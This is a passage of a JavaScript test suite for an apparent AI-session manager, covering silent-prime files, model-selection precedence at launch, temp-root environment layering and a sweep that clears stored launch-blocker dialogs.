      // than failing on whatever stale tmux state may exist on the test host.
      tmux.hasSession = (name) => name === 'silent-prime-test';
      enginesModule.detectEngine = () => ({ available: true, path: '/usr/bin/claude' });

      const project = store.projects.getByName('silent-prime-test');
      // Explicit silentPrime=false — post-#129 the default is true, so the
      // test now has to be explicit about the silent-off state it's testing.
      store.projectConfig.save(project.path, {
        engine: 'claude',
        silentPrime: false
      });
      const result = sessions.launchSession('silent-prime-test');
      assert.equal(result.error, null);

      const primeFile = path.join(project.path, '.tangleclaw', 'session-prime.md');
      assert.equal(fs.existsSync(primeFile), false, 'prime file should not be written when silent is off');
    });

    it('launchSession does NOT write prime file when engine lacks supportsSilentPrime capability', () => {
      // Stub the claude engine profile to drop the supportsSilentPrime capability,
      // then assert silentPrime=true in projConfig is ignored gracefully.
      // Mirror the orphan-adoption pattern from the launchSession tests above:
      // pretend a tmux session exists so launchSession kills+recreates rather
      // than failing on whatever stale tmux state may exist on the test host.
      tmux.hasSession = (name) => name === 'silent-prime-test';
      enginesModule.detectEngine = () => ({ available: true, path: '/usr/bin/claude' });

      const project = store.projects.getByName('silent-prime-test');
      store.projectConfig.save(project.path, {
        engine: 'claude',
        silentPrime: true
      });

      // launchSession reads the engine profile via store.engines.get (not the
      // availability-enriched variant) — patch there so silentPrime resolves to false.
      const origGet = store.engines.get;
      store.engines.get = (id) => {
        const real = origGet(id);
        if (real && real.capabilities) {
          return { ...real, capabilities: { ...real.capabilities, supportsSilentPrime: false } };
        }
        return real;
      };
      try {
        const result = sessions.launchSession('silent-prime-test');
        assert.equal(result.error, null);
        const primeFile = path.join(project.path, '.tangleclaw', 'session-prime.md');
        assert.equal(fs.existsSync(primeFile), false,
          'engines without supportsSilentPrime should fall back to typed prime even if user opted in');
      } finally {
        store.engines.get = origGet;
      }
    });

    it('launchSession writes the re-entry preamble beside the prime, and removes both when silent prime goes off (#1761)', () => {
      tmux.hasSession = (name) => name === 'silent-prime-test';
      enginesModule.detectEngine = () => ({ available: true, path: '/usr/bin/claude' });
      const project = store.projects.getByName('silent-prime-test');
      const reentryFile = path.join(project.path, '.tangleclaw', 'session-reentry.md');

      store.projectConfig.save(project.path, { engine: 'claude', silentPrime: true });
      assert.equal(sessions.launchSession('silent-prime-test').error, null);
      assert.equal(fs.existsSync(reentryFile), true, 'the preamble is written with the prime');
      const written = fs.readFileSync(reentryFile, 'utf8');
      assert.match(written, /not a new launch/);
      assert.ok(written.includes('silent-prime-test'), 'it names the project the session owns');

      store.projectConfig.save(project.path, { engine: 'claude', silentPrime: false });
      assert.equal(sessions.launchSession('silent-prime-test').error, null);
      assert.equal(fs.existsSync(reentryFile), false,
        'a preamble left behind would introduce a prime that no longer exists');
    });

    it('_removePrimeFile removes the re-entry preamble even when the prime is already gone (#1761)', () => {
      const project = store.projects.getByName('silent-prime-test');
      const reentryFile = sessions._writeReentryFile(project.path, project);
      assert.ok(reentryFile && fs.existsSync(reentryFile), 'precondition: preamble written');
      sessions._removePrimeFile(project.path);
      assert.equal(fs.existsSync(reentryFile), false);
    });

    it('DEFAULT_PROJECT_CONFIG.silentPrime is true (#129 — soak satisfied)', () => {
      // Pre-#129 this was false (opt-in until proven stable). After ~2 weeks of
      // soak with no regressions, the default flipped to true. Projects that
      // explicitly persisted `silentPrime: false` continue to honor that; the
      // capability gate (`engineProfile.capabilities.supportsSilentPrime`)
      // protects non-Claude engines regardless of the default.
      const projDir = path.join(projectsDir, 'silentprime-default-check');
      fs.mkdirSync(projDir, { recursive: true });
      try {
        const cfg = store.projectConfig.load(projDir);
        assert.equal(cfg.silentPrime, true);
      } finally {
        fs.rmSync(projDir, { recursive: true, force: true });
      }
    });

    // ── Chunk 3: prime-file cleanup on silent→typed transition ──

    it('_removePrimeFile removes session-prime.md and returns true', () => {
      const project = store.projects.getByName('silent-prime-test');
      sessions._writePrimeFile(project.path, 'stale prime body');
      const primeFile = path.join(project.path, '.tangleclaw', 'session-prime.md');
      assert.equal(fs.existsSync(primeFile), true, 'precondition: prime file written');

      const result = sessions._removePrimeFile(project.path);
      assert.equal(result, true);
      assert.equal(fs.existsSync(primeFile), false, 'prime file should be gone');
    });

    it('_removePrimeFile returns false when prime file is absent (no-op)', () => {
      const project = store.projects.getByName('silent-prime-test');
      // Ensure the file does NOT exist
      const primeFile = path.join(project.path, '.tangleclaw', 'session-prime.md');
      try { fs.unlinkSync(primeFile); } catch {}

      const result = sessions._removePrimeFile(project.path);
      assert.equal(result, false);
    });

    it('_removePrimeFile is non-throwing when unlink itself fails (exercises catch arm)', () => {
      // Pre-fix Mn2 from final Critic: the original test passed a missing path
      // and exited via the `existsSync === false` branch, never reaching the
      // catch. Stub fs.unlinkSync to throw so we genuinely test the catch path.
      const project = store.projects.getByName('silent-prime-test');
      sessions._writePrimeFile(project.path, 'will be unlinked');
      const fs2 = require('node:fs');
      const original = fs2.unlinkSync;
      fs2.unlinkSync = () => { throw new Error('simulated EACCES'); };
      try {
        const result = sessions._removePrimeFile(project.path);
        assert.equal(result, false, 'returns false when unlink throws');
      } finally {
        fs2.unlinkSync = original;
        // Real cleanup so we don't leak the prime file into other tests.
        try { fs2.unlinkSync(path.join(project.path, '.tangleclaw', 'session-prime.md')); } catch {}
      }
    });

    it('launchSession removes stale prime file when silentPrime flips to false', () => {
      // The transition path: silentPrime was on (file exists), user toggles off,
      // next session launch should clean up the stale file so the SessionStart
      // hook (still installed) doesn't replay yesterday's prime.
      tmux.hasSession = (name) => name === 'silent-prime-test';
      enginesModule.detectEngine = () => ({ available: true, path: '/usr/bin/claude' });

      const project = store.projects.getByName('silent-prime-test');
      // Pre-seed a stale prime file (from a prior silent session)
      sessions._writePrimeFile(project.path, '# stale prime from yesterday\n');
      const primeFile = path.join(project.path, '.tangleclaw', 'session-prime.md');
      assert.equal(fs.existsSync(primeFile), true, 'precondition: stale file present');

      // silentPrime now false (the off-by-default config)
      store.projectConfig.save(project.path, {
        engine: 'claude',
        silentPrime: false
      });

      const result = sessions.launchSession('silent-prime-test');
      assert.equal(result.error, null);

      assert.equal(fs.existsSync(primeFile), false,
        'stale prime file should be removed when silentPrime is off');
    });
  });

  // #3441, Architect Ruling A683-3441-2: launch precedence is one-shot
  // override > the project's own selection > the global default
  // (config.defaultModel/defaultEffort). Each case below sets up the
  // minimum one tier needed and lets model confirmation itself prove
  // which value `launchSession` actually resolved -- a launch refused
  // for a model named in the error is proof that value was the one
  // reaching the check, not merely stored somewhere. installTmuxGuard()
  // (file-level `before`) makes tmux unreachable, so a refusal here
  // never reaches process spawning either way.
  describe('launch precedence: one-shot override > project selection > global default (#3441)', () => {
    let savedConfig;
    // Required fresh here, same convention every other describe in this
    // file follows (e.g. `generatePrimePrompt` above) -- `sessions` is not
    // a shared variable at the outer scope.
    const sessions = require('../lib/sessions');
    const engineModels = require('../lib/engine-models');
    const engines = require('../lib/engines');
    const tmux = require('../lib/tmux');
    let realCheckSelection;
    let realResolveRetirement;
    let realDetectEngine;
    let realHasSession;
    let realCreateSession;
    beforeEach(() => {
      savedConfig = store.config.load();
      // #3441 Testament-pool finding: on a machine with no real `claude`
      // binary installed, `launchSession`'s OWN engine-availability check
      // (`engines.detectEngine(...).available`) refuses the launch before
      // ever reaching model resolution, with no `.code` set -- the exact
      // `actual: undefined` symptom a pool run surfaced that this file
      // alone, on a dev machine with Claude Code actually installed, never
      // exercises. Stubbed the same way `test/projects.test.js`'s own
      // model-launch tests already do (`engines.detectEngine =
      // detectWithCodex(...)`, `tmux.hasSession`/`createSession`), so these
      // tests reach the precedence logic under test regardless of what is
      // actually installed on the machine running them.
      realDetectEngine = engines.detectEngine;
      realHasSession = tmux.hasSession;
      realCreateSession = tmux.createSession;
      engines.detectEngine = () => ({ available: true, path: '/usr/bin/claude' });
      tmux.hasSession = () => false;
      tmux.createSession = () => true;
      // Deterministic model/effort validation, independent of whichever
      // real (or any other file's leaked) `engineModels.checkSelection`
      // implementation is live: these tests are about precedence, not
      // about `checkSelection`'s own correctness (covered elsewhere).
      realCheckSelection = engineModels.checkSelection;
      realResolveRetirement = engineModels.resolveModelRetirementForLaunch;
      engineModels.checkSelection = (profile, modelId) => (typeof modelId === 'string' && modelId.includes('not-a-real')
        ? { ok: false, code: 'MODEL_NOT_OFFERED', reason: `"${modelId}" is not a model offered` }
        : { ok: true });
      engineModels.resolveModelRetirementForLaunch = () => ({ retired: false });
    });
    afterEach(() => {
      engines.detectEngine = realDetectEngine;
      tmux.hasSession = realHasSession;
      tmux.createSession = realCreateSession;
      store.config.save(savedConfig);
      engineModels.checkSelection = realCheckSelection;
      engineModels.resolveModelRetirementForLaunch = realResolveRetirement;
    });

    function makeProject(name) {
      const dir = path.join(projectsDir, name);
      fs.mkdirSync(dir, { recursive: true });
      return store.projects.create({ name, path: dir, engine: 'claude' });
    }

    it('falls back to the global default model/effort when the project has none of its own', async () => {
      const config = store.config.load();
      config.defaultEngine = 'claude';
      config.defaultModel = 'not-a-real-global-default-model';
      config.defaultEffort = null;
      store.config.save(config);
      makeProject('v3441-global-default-proj');
      const r = sessions.launchSession('v3441-global-default-proj', {});
      assert.equal(r.code, 'MODEL_UNCONFIRMED', 'the global default reached model confirmation');
      assert.match(r.error, /not-a-real-global-default-model/);
    });

    it('the project\'s own selected model wins over the global default', async () => {
      const config = store.config.load();
      config.defaultEngine = 'claude';
      config.defaultModel = 'claude-opus-5-5';
      store.config.save(config);
      const proj = makeProject('v3441-project-wins-proj');
      store.projectConfig.save(proj.path, { model: 'not-a-real-project-model' });
      const r = sessions.launchSession('v3441-project-wins-proj', {});
      assert.equal(r.code, 'MODEL_UNCONFIRMED');
      assert.match(r.error, /not-a-real-project-model/, 'the project\'s own selection reached confirmation, not the valid global default');
    });

    it('a one-shot override wins over both the project selection and the global default', async () => {
      const config = store.config.load();
      config.defaultEngine = 'claude';
      config.defaultModel = 'claude-opus-5-5';
      store.config.save(config);
      const proj = makeProject('v3441-oneshot-wins-proj');
      store.projectConfig.save(proj.path, { model: 'claude-opus-5-5' });
      const r = sessions.launchSession('v3441-oneshot-wins-proj', { model: 'not-a-real-oneshot-model' });
      assert.equal(r.code, 'MODEL_UNCONFIRMED');
      assert.match(r.error, /not-a-real-oneshot-model/);
    });

    it('the global default never applies to a launch whose effective engine differs from config.defaultEngine', async () => {
      // `claude` is the only installed engine this test environment resolves
      // (`availableEngines`-style guards elsewhere in this file); a default
      // set for a DIFFERENT engine than the one this launch actually uses
      // must not leak in, per `defaultModelApplies`'s own engine check.
      const config = store.config.load();
      config.defaultEngine = 'codex';
      config.defaultModel = 'not-a-real-codex-only-model';
      store.config.save(config);
      makeProject('v3441-no-leak-proj');
      const r = sessions.launchSession('v3441-no-leak-proj', {});
      assert.notEqual(r.code, 'MODEL_UNCONFIRMED', 'a default scoped to codex must not be judged against claude');
      try {
        if (r.session) store.sessions.kill(r.session.id, 'test cleanup');
      } finally { /* best-effort */ }
    });

    it('falls through to the global default when the project\'s own model is not eligible for an engine-overridden launch (R-Gate R1 W1, PR #3498)', async () => {
      // The bug: `candidateModel` picked any truthy project model before
      // checking `ownEngineForModel`, so an eligible global default never
      // got a chance -- the launch silently skipped model validation
      // entirely instead of falling through to the configured default.
      const config = store.config.load();
      config.defaultEngine = 'codex';
      config.defaultModel = 'not-a-real-codex-default-model';
      config.defaultEffort = null;
      store.config.save(config);
      const proj = makeProject('v3441-fallthrough-proj');
      store.projectConfig.save(proj.path, { model: 'claude-opus-5-5' });
      const r = sessions.launchSession('v3441-fallthrough-proj', { engineOverride: 'codex' });
      assert.equal(r.code, 'MODEL_UNCONFIRMED', 'the ineligible project model must fall through to the global default, not be silently skipped');
      assert.match(r.error, /not-a-real-codex-default-model/);
    });
  });
});

describe('private temp root in the pane environment (#1904)', () => {
  const sessions = require('../lib/sessions');
  const engineTempRoot = require('../lib/engine-temp-root');
  const project = { id: 7 };

  it('layers the root above the ambient floor and below the profile\'s own launch.env', () => {
    const tempEnv = { CLAUDE_CODE_TMPDIR: '/private/root', TANGLECLAW_LAUNCH_ID: 'from-root' };
    const env = sessions._paneEnvironment(project, { launch: { env: {} } }, 'launch-1', null, tempEnv);
    assert.equal(env.CLAUDE_CODE_TMPDIR, '/private/root');
    assert.equal(env.TANGLECLAW_LAUNCH_ID, 'from-root', 'the root layer sits above the floor');

    const operator = sessions._paneEnvironment(project, { launch: { env: { CLAUDE_CODE_TMPDIR: '/operator/choice' } } }, 'launch-1', null, tempEnv);
    assert.equal(operator.CLAUDE_CODE_TMPDIR, '/operator/choice', 'a profile that names the variable keeps it');
  });

  it('adds nothing when no root applies', () => {
    const env = sessions._paneEnvironment(project, { launch: { env: {} } }, 'launch-1', null);
    assert.equal(env.CLAUDE_CODE_TMPDIR, undefined);
  });

  it('resolves against the store\'s live base, so a relocated store never touches the real home', () => {
    const seen = [];
    const original = engineTempRoot.resolve;
    engineTempRoot.resolve = (args) => { seen.push(args); return { state: 'not-declared', env: {} }; };
    try {
      sessions._privateTempRoot('claude', { capabilities: {} }, 'proj');
    } finally {
      engineTempRoot.resolve = original;
    }
    assert.equal(seen.length, 1);
    assert.equal(seen[0].baseDir, store._getBasePath());
    assert.equal(seen[0].engineId, 'claude');
  });

  it('summarizes each state for the launch result without leaking internals', () => {
    assert.equal(sessions._privateTempRootSummary({ state: 'not-declared', env: {} }), null);
    assert.deepEqual(sessions._privateTempRootSummary({ state: 'applied', dir: '/r', env: { X: '/r' } }), { state: 'applied', dir: '/r' });
    assert.deepEqual(sessions._privateTempRootSummary({ state: 'operator-set', env: {}, source: 'TangleClaw environment' }),
      { state: 'operator-set', source: 'TangleClaw environment' });
    const refused = sessions._privateTempRootSummary({
      state: 'refused', env: {},
      failure: { path: '/a', problem: 'world-writable', uid: 0 },
      remediation: 'fix /a',
      defaultRoot: { path: '/private/tmp', failure: { problem: 'world-writable' }, remediation: 'sudo chmod +t /private/tmp' }
    });
    assert.deepEqual(refused, {
      state: 'refused', refusedPath: '/a', problem: 'world-writable', remediation: 'fix /a',
      defaultRoot: { path: '/private/tmp', usable: false, remediation: 'sudo chmod +t /private/tmp' }
    });
  });
});

describe('stored launch blockers are kept true when nothing reads them (#2451)', () => {
  const sessions = require('../lib/sessions');
  const tmux = require('../lib/tmux');
  const startupDialog = require('../lib/startup-dialog');
  const { setConsoleStream } = require('../lib/logger');
  const realProbe = tmux.probeSession;
  const realLook = startupDialog.look;
  const BLOCKER = Object.freeze({ code: 'trust_required', label: 'folder trust dialog', meaning: 'Answer it in the pane.', engineId: 'claude' });
  // What one look at a pane answers. How a frame is read as each of these is
  // the subject of test/startup-dialog.test.js; here only the answer matters.
  const AT_PROMPT = Object.freeze({ declared: true, dialog: null, suspect: null, clear: true, noncomposer: false, unread: null, promptKnown: true, unreadable: null, unresolved: null });
  const AT_DIALOG = Object.freeze({ ...AT_PROMPT, clear: false, dialog: { code: 'trust_required', label: 'folder trust dialog', meaning: 'Answer it in the pane.' } });
  const UNREAD = Object.freeze({ ...AT_PROMPT, clear: false, unread: 'the pane read came back empty' });
  let base;
  let counter = 0;
  let looks;
  let probes;

  before(() => {
    base = fs.mkdtempSync(path.join(os.tmpdir(), 'tc-blocker-sweep-'));
    store._setBasePath(base);
    store.init();
  });

  after(() => {
    try { store.close(); } catch { /* already closed */ }
    fs.rmSync(base, { recursive: true, force: true });
  });

  beforeEach(() => {
    looks = [];
    probes = [];
    tmux.probeSession = (name) => { probes.push(name); return { answered: true, live: true, cause: null }; };
    startupDialog.look = (name) => { looks.push(name); return AT_PROMPT; };
  });

  afterEach(() => {
    tmux.probeSession = realProbe;
    startupDialog.look = realLook;
    sessions.stopLaunchBlockerSweep();
    for (const project of store.projects.list()) {
      const active = store.sessions.getActive(project.id);
      if (active) store.sessions.markCrashed(active.id, 'test cleanup');
    }
  });

  /**
   * A project with a live session, optionally carrying a stored blocker and
   * the `FIRST_TURN_DEFERRED_EVENT` marker a real `_deferEngineInit` deferral
   * would have left beside it, carrying whichever of deliveryBase/
   * pasteOutcomeBase that launch actually used (#2193; PM ruling on PRR-B C2).
   * @param {{blocker?: boolean, deferred?: boolean, carrier?: ('rules'|'pointer'),
   *   pasteOwed?: boolean, kickoffOwed?: boolean}} [opts] - Whether to store a blocker; whether
   *   it carries the matching deferral marker (false models a LATER, unrelated dialog
   *   `_reconcileLaunchBlocker` set after the first turn already delivered — PRR-B C1); which
   *   carrier the (simulated) launch used — 'rules' (deliveryBase, the ordinary path) or
   *   'pointer' (pasteOutcomeBase, the pull-pointer path); whether a paste/kickoff was owed at
   *   all (Addendum A483-R5 — a silent-prime/no-rules launch may owe neither, one, or both)
   * @returns {{project: object, session: object}}
   */
  const live = ({ blocker = true, deferred = true, carrier = 'rules', pasteOwed = true, kickoffOwed = false } = {}) => {
    counter += 1;
    const name = `sweep-proj-${counter}`;
    const project = store.projects.create({ name, path: path.join(base, name), engine: 'claude' });
    const session = store.sessions.start({ projectId: project.id, engineId: 'claude', tmuxSession: `sweep-${counter}` });
    if (blocker) {
      const updated = store.sessions.setLaunchBlocker(session.id, BLOCKER);
      if (deferred && updated && updated.launchBlocker) {
        store.activity.log({
          projectId: project.id, sessionId: session.id, eventType: sessions.FIRST_TURN_DEFERRED_EVENT,
          detail: {
            code: updated.launchBlocker.code, observedAt: updated.launchBlocker.observedAt,
            pasteOwed, kickoffOwed,
            deliveryBase: carrier === 'rules'
              ? { sessionId: session.id, projectId: project.id, engineId: 'claude', kind: 'startup', ruleIds: [], digest: '' }
              : null,
            pasteOutcomeBase: carrier === 'pointer'
              ? { sessionId: session.id, projectId: project.id, engineId: 'claude' }
              : null
          }
        });
      }
    }
    return { project, session };
  };
  const crashCause = (sessionId) => {
    store.sessions.markCrashed(sessionId, 'tmux session died');
    const [event] = store.activity.query({ sessionId, eventType: 'session.crashed' });
    return event.detail.cause;
  };

  it('the issue\'s case: answered and unread, the sweep clears it, and a later death names no dialog', () => {
    const { session } = live();
    assert.deepEqual(sessions.reconcileStoredLaunchBlockers(), { checked: 1, cleared: 1, kept: 0 });
    assert.equal(store.sessions.get(session.id).launchBlocker, null);
    assert.equal(crashCause(session.id), undefined);
  });

  it('a dialog still on the pane keeps its blocker, and a death then names it', () => {
    const { session } = live();
    startupDialog.look = (name) => { looks.push(name); return AT_DIALOG; };
    assert.deepEqual(sessions.reconcileStoredLaunchBlockers(), { checked: 1, cleared: 0, kept: 1 });
    assert.equal(store.sessions.get(session.id).launchBlocker.code, 'trust_required');
    assert.equal(crashCause(session.id), 'trust_required');
  });

  it('an empty or unreadable pane changes nothing: unread is not answered', () => {
    const { session } = live();
    const before = store.sessions.get(session.id).launchBlocker;
    startupDialog.look = (name) => { looks.push(name); return UNREAD; };
    assert.deepEqual(sessions.reconcileStoredLaunchBlockers(), { checked: 1, cleared: 0, kept: 1 });
    assert.deepEqual(store.sessions.get(session.id).launchBlocker, before, 'the row was not rewritten');
  });

  it('a pane tmux says is dead is not read, not written, and not marked crashed by the sweep', () => {
    const { session } = live();
    tmux.probeSession = (name) => { probes.push(name); return { answered: true, live: false, cause: null }; };
    assert.deepEqual(sessions.reconcileStoredLaunchBlockers(), { checked: 0, cleared: 0, kept: 0 });
    assert.deepEqual(looks, []);
    const row = store.sessions.get(session.id);
    assert.equal(row.status, 'active', 'recording a death stays with the paths that do it');
    assert.equal(row.launchBlocker.code, 'trust_required');
  });

  it('a pane tmux did not answer for is not read, and its blocker stands', () => {
    const { session } = live();
    tmux.probeSession = (name) => { probes.push(name); return { answered: false, live: false, cause: 'timeout' }; };
    sessions.reconcileStoredLaunchBlockers();
    assert.deepEqual(looks, []);
    assert.equal(store.sessions.get(session.id).launchBlocker.code, 'trust_required');
  });

  it('a session with no stored blocker costs no tmux call and no pane read', () => {
    live({ blocker: false });
    assert.deepEqual(sessions.reconcileStoredLaunchBlockers(), { checked: 0, cleared: 0, kept: 0 });
    assert.deepEqual(probes, []);
    assert.deepEqual(looks, []);
  });

  it('one project that cannot be checked is logged, and the next is still swept', () => {
    const broken = live();
    const fine = live();
    tmux.probeSession = (name) => {
      if (name === broken.session.tmuxSession) throw new Error('tmux exploded');
      return { answered: true, live: true, cause: null };
    };
    let out = '';
    setConsoleStream({ write: (chunk) => { out += chunk; } });
    setLevel('warn');
    try {
      assert.deepEqual(sessions.reconcileStoredLaunchBlockers(), { checked: 1, cleared: 1, kept: 0 });
    } finally {
      setLevel('error');
      setConsoleStream(null);
    }
    assert.match(out, /Could not check a session's stored launch blocker/);
    assert.match(out, /tmux exploded/);
    assert.equal(store.sessions.get(fine.session.id).launchBlocker, null);
    assert.equal(store.sessions.get(broken.session.id).launchBlocker.code, 'trust_required');
  });

  it('a clear that fails is not counted as cleared: the blocker stands, and the next sweep clears it', () => {
    const { session } = live();
    const realClear = store.sessions.clearLaunchBlocker;
    let clears = 0;
    store.sessions.clearLaunchBlocker = (id) => {
      clears += 1;
      if (clears === 1) throw new Error('database is locked');
      return realClear(id);
    };
    try {
      assert.deepEqual(sessions.reconcileStoredLaunchBlockers(), { checked: 1, cleared: 0, kept: 1 }, 'the first sweep claims nothing it did not do');
      assert.equal(store.sessions.get(session.id).launchBlocker.code, 'trust_required');
      assert.deepEqual(sessions.reconcileStoredLaunchBlockers(), { checked: 1, cleared: 1, kept: 0 });
    } finally {
      store.sessions.clearLaunchBlocker = realClear;
    }
    assert.equal(clears, 2);
    assert.equal(store.sessions.get(session.id).launchBlocker, null);
    assert.equal(crashCause(session.id), undefined);
  });

  describe('_deferredFirstTurnOwed (#2193, Addendum A483-R5)', () => {
    const CLAUDE_PROFILE = { capabilities: { supportsPrimePrompt: true } };
    const NO_PASTE_PROFILE = { capabilities: { supportsPrimePrompt: false } };

    it('an interactive-paste launch owes the paste, never a separate kickoff', () => {
      // Mutually exclusive by construction, not just by convention here:
      // `pasteOwed` requires `!silentPrime`, `kickoffOwed` requires
      // `silentPrime` -- `launchKickoff.kickoff()` itself returns
      // 'not-silent' immediately for a non-silent launch (PRR-B round 3,
      // verified against lib/launch-kickoff.js), since the pasted prime is
      // itself the first turn and there is nothing left to kick off.
      assert.deepEqual(
        sessions._deferredFirstTurnOwed({
          primeText: 'hello', silentPrime: false, engineProfile: CLAUDE_PROFILE,
          kickoffCtx: { hasSequence: true }, nativeStartup: false
        }),
        { pasteOwed: true, kickoffOwed: false }
      );
    });

    it('a silent-prime launch with a sequence owes the kickoff, never the paste', () => {
      assert.deepEqual(
        sessions._deferredFirstTurnOwed({
          primeText: 'hello', silentPrime: true, engineProfile: CLAUDE_PROFILE,
          kickoffCtx: { hasSequence: true }, nativeStartup: false
        }),
        { pasteOwed: false, kickoffOwed: true }
      );
    });

    it('a no-sequence SILENT launch owes no kickoff either (Critic BLOCKING finding): !nativeStartup alone is not enough', () => {
      // nativeStartup REQUIRES hasSequence, but not the reverse: a legacy
      // (non-native) launch with no sequence to read is `nativeStartup: false`
      // too. Testing only `!nativeStartup` misreads this shape as owing a
      // kickoff `launchKickoff.kickoff()` itself would answer 'no-sequence'
      // for, doing nothing -- exactly the false-positive Critic caught.
      assert.deepEqual(
        sessions._deferredFirstTurnOwed({
          primeText: 'hello', silentPrime: true, engineProfile: CLAUDE_PROFILE,
          kickoffCtx: { hasSequence: false }, nativeStartup: false
        }),
        { pasteOwed: false, kickoffOwed: false }
      );
    });

    it('no primeText (no-rules): paste not owed, whatever silentPrime/kickoff say', () => {
      assert.deepEqual(
        sessions._deferredFirstTurnOwed({
          primeText: null, silentPrime: false, engineProfile: CLAUDE_PROFILE,
          kickoffCtx: { hasSequence: true }, nativeStartup: false
        }),
        { pasteOwed: false, kickoffOwed: false }
      );
    });

    it('an engine with no prime channel at all: paste not owed, regardless of kickoff', () => {
      assert.deepEqual(
        sessions._deferredFirstTurnOwed({
          primeText: 'hello', silentPrime: false, engineProfile: NO_PASTE_PROFILE,
          kickoffCtx: { hasSequence: true }, nativeStartup: false
        }),
        { pasteOwed: false, kickoffOwed: false }
      );
    });

    it('no kickoffCtx at all (a caller that is not launching a real session): neither owed regardless of the rest', () => {
      assert.deepEqual(
        sessions._deferredFirstTurnOwed({
          primeText: 'hello', silentPrime: false, engineProfile: CLAUDE_PROFILE,
          kickoffCtx: null, nativeStartup: false
        }),
        { pasteOwed: true, kickoffOwed: false }
      );
    });

    it('a native-startup launch: kickoff withheld to the bootstrap, never owed here, even silent with a sequence', () => {
      assert.deepEqual(
        sessions._deferredFirstTurnOwed({
          primeText: 'hello', silentPrime: true, engineProfile: CLAUDE_PROFILE,
          kickoffCtx: { hasSequence: true }, nativeStartup: true
        }),
        { pasteOwed: false, kickoffOwed: false }
      );
    });
  });

  describe('on a timer', () => {
    const realSetInterval = global.setInterval;
    const realClearInterval = global.clearInterval;
    let armed;
    let cleared;

    beforeEach(() => {
      armed = [];
      cleared = [];
      global.setInterval = (fn, ms) => {
        const timer = { fn, ms, unrefed: false, unref() { this.unrefed = true; return this; } };
        armed.push(timer);
        return timer;
      };
      global.clearInterval = (timer) => { cleared.push(timer); };
    });

    afterEach(() => {
      sessions.stopLaunchBlockerSweep();
      global.setInterval = realSetInterval;
      global.clearInterval = realClearInterval;
    });

    it('start arms one unref\'d timer at the monitors\' cadence, a second start does nothing, and stop clears it', () => {
      sessions.startLaunchBlockerSweep();
      sessions.startLaunchBlockerSweep();
      assert.equal(armed.length, 1);
      assert.equal(armed[0].ms, sessions.LAUNCH_BLOCKER_SWEEP_MS);
      assert.equal(armed[0].ms, 15_000);
      assert.equal(armed[0].unrefed, true, 'never holds the process open');
      sessions.stopLaunchBlockerSweep();
      assert.deepEqual(cleared, [armed[0]]);
      sessions.stopLaunchBlockerSweep();
      assert.equal(cleared.length, 1, 'a stop with nothing running does nothing');
      sessions.startLaunchBlockerSweep({ intervalMs: 50 });
      assert.equal(armed.length, 2, 'a stopped sweep can be started again');
      assert.equal(armed[1].ms, 50);
    });

    it('a tick runs the sweep', () => {
      const { session } = live();
      sessions.startLaunchBlockerSweep();
      armed[0].fn();
      assert.equal(store.sessions.get(session.id).launchBlocker, null);
    });

    it('a blocker stored before a restart is still there until the first tick, which clears it with no reader', () => {
      const { session } = live();
      sessions.startLaunchBlockerSweep();
      assert.equal(store.sessions.get(session.id).launchBlocker.code, 'trust_required', 'the restart-dropped-turn record (below) does not clear it; only a tick does');
      assert.deepEqual(looks, []);
      armed[0].fn();
      assert.equal(store.sessions.get(session.id).launchBlocker, null);
      assert.equal(crashCause(session.id), undefined);
    });

    it('the issue\'s own case, ordinary (deliveryBase) carrier: a restart-dropped first turn is recorded once, durably, before the first tick (#2193)', () => {
      const { project, session } = live({ carrier: 'rules' });
      assert.deepEqual(store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT }), []);
      sessions.startLaunchBlockerSweep();
      assert.deepEqual(looks, [], 'the record reads the stored row, never the pane');
      const events = store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT });
      assert.equal(events.length, 1);
      assert.equal(events[0].projectId, project.id);
      assert.deepEqual(events[0].detail, {
        code: 'trust_required', label: 'folder trust dialog', meaning: 'Answer it in the pane.', engineId: 'claude',
        observedAt: store.sessions.get(session.id).launchBlocker.observedAt
      });
      // Closes #2193 PRR-B C2: this also rides the delivery ledger
      // GET /api/launch-sequences already reads (server.js), with no change
      // to that route.
      const delivered = store.sessionRuleDeliveries.listForSession(session.id);
      assert.equal(delivered.length, 1);
      assert.equal(delivered[0].channel, 'prime-paste');
      assert.equal(delivered[0].outcome, 'skipped');
      assert.match(delivered[0].skipReason, /restarted/);
      // The record does not stand in for the clearing sweep: the first tick
      // still reconciles the blocker against the pane exactly as before.
      armed[0].fn();
      assert.equal(store.sessions.get(session.id).launchBlocker, null);
    });

    it('the same, pull-pointer (pasteOutcomeBase) carrier: rides pasteOutcome (PM ruling on PRR-B C2) instead of rulesDelivery (#2193)', () => {
      const { project, session } = live({ carrier: 'pointer' });
      assert.deepEqual(store.activity.query({ sessionId: session.id, eventType: sessions.POINTER_PASTE_OUTCOME_EVENT }), []);
      sessions.startLaunchBlockerSweep();
      const pasted = store.activity.query({ sessionId: session.id, eventType: sessions.POINTER_PASTE_OUTCOME_EVENT });
      assert.equal(pasted.length, 1);
      assert.equal(pasted[0].projectId, project.id);
      assert.equal(pasted[0].detail.engineId, 'claude');
      assert.equal(pasted[0].detail.outcome, sessions._pointerPasteIsGated('claude') ? 'readiness-gated' : 'blind');
      assert.match(pasted[0].detail.detail, /restarted/);
      // No rules-delivery row for this carrier — that ledger is not what this launch used.
      assert.deepEqual(store.sessionRuleDeliveries.listForSession(session.id), []);
      const dropped = store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT });
      assert.equal(dropped.length, 1);
    });

    it('ordinary carrier: a paste that genuinely SUCCEEDED despite a failed blocker-clear is not reported as dropped (PRR-B round 3)', () => {
      // Reachable, verified: `_deferEngineInit`'s `.then()` calls `run()` --
      // the actual paste attempt -- even when `clearLaunchBlocker` THREW and
      // left the blocker stored (the catch there only logs). A genuinely
      // delivered paste can therefore leave a real row on this channel
      // beside a blocker that still matches this marker.
      const { project, session } = live({ carrier: 'rules' });
      store.sessionRuleDeliveries.record({
        sessionId: session.id, projectId: project.id, engineId: 'claude', channel: 'prime-paste', outcome: 'delivered'
      });
      assert.deepEqual(sessions.reconcileDeferredFirstTurnsOnRestart(), { flagged: 0 });
      assert.equal(store.sessionRuleDeliveries.listForSession(session.id).length, 1, 'untouched -- not overwritten or duplicated');
      assert.deepEqual(store.activity.query({ sessionId: session.id, eventType: sessions.FIRST_TURN_DROPPED_ON_RESTART_EVENT }), []);
    });

